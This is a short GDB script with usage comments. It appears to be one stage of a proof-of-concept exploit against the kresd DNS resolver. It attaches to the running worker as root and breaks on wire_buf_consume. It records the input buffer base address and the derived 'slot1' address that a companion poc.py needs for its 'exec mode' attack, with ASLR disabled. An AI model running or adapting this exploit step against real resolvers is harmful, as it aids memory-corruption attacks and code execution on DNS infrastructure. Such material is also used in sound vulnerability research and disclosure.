# Deterministic pers_inbuf oracle (ASLR-off precondition).
#
# With kernel.randomize_va_space = 0 the per-connection input buffer lands at a
# fixed address for a given build, so a single observation is enough to drive
# the exec-mode attack. Attach to the running kresd worker and send five
# escalation frames (poc.py probe) to trip this breakpoint:
#
#   sudo gdb -batch -p "$(pidof /usr/sbin/kresd)" -x probe.gdb &
#   sudo ./venv/bin/python3 poc.py probe
#
# The captured line "CONSUME: buf=0x..." is the pers_inbuf base;
# slot+1 = buf + 6144 (0x1800) is what exec mode expects in --slot1.

set pagination off
set confirm off
set logging file /tmp/pers_inbuf_oracle.txt
set logging overwrite on
set logging redirect on
set logging enabled on

break wire_buf_consume
commands
  silent
  set $wb  = (unsigned long)$rdi
  set $len = (unsigned long)$rsi
  set $siz = *(unsigned long*)($wb + 8)
  # len==1438 && size==6960 uniquely identifies the post-F5 escalated buffer
  if $len == 1438 && $siz == 6960
    printf "CONSUME: buf=0x%lx  slot1=0x%lx\n", *(unsigned long*)$wb, *(unsigned long*)$wb + 6144
  end
  continue
end
continue
